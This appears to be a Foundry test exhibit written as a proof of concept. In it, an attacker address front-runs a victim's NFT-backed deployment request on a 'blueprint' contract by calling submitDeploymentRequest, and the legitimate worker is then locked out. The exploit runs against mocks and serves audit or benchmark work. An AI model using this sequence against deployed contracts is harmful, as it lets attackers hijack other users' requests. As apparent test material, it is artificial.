// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_108_L05_r1 is ExhibitHarness {
    MockERC721 internal nft;

    address internal constant VICTIM = address(0xBEEF);
    address internal constant LEGIT = address(0xCAFE);
    address internal constant ATTACKER = address(0xBAD);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setupNft();

        bool okBefore = _beforeProbe();
        assertTrue(okBefore, "legit worker claim failed before attack");

        (bytes32 projB, bytes32 reqB) = _victimNftRequest();

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(projB, reqB);

        (, address deployWorker) = blueprint.requestDeploymentStatus(reqB);
        assertEq(deployWorker, ATTACKER, "request not bound to attacker");

        bool okAfter = _afterProbe(projB, reqB);
        assertFalse(okAfter, "legit worker claimed after attack");
    }

    function _setupNft() internal {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
    }

    function _beforeProbe() internal returns (bool okBefore) {
        bytes32 projA = keccak256("projA");
        vm.prank(address(0xA11CE1));
        bytes32 reqA = blueprint.createProjectIDAndDeploymentRequest(projA, "proposalA", "serverA");

        vm.prank(LEGIT);
        okBefore = _probe(
            "legitWorkerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projA, reqA)
        );
    }

    function _victimNftRequest() internal returns (bytes32 projB, bytes32 reqB) {
        uint256 tokenId = 42;
        nft.mint(VICTIM, tokenId);

        projB = keccak256("projB");
        vm.prank(VICTIM);
        reqB = blueprint.createAgentWithNFT(projB, "proposalB", address(0), "serverB", tokenId);

        assertEq(uint8(blueprint.nftTokenIdMap(tokenId)), 2, "NFT token not locked");
    }

    function _afterProbe(bytes32 projB, bytes32 reqB) internal returns (bool okAfter) {
        vm.prank(LEGIT);
        okAfter = _probe(
            "legitWorkerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projB, reqB)
        );
    }
}
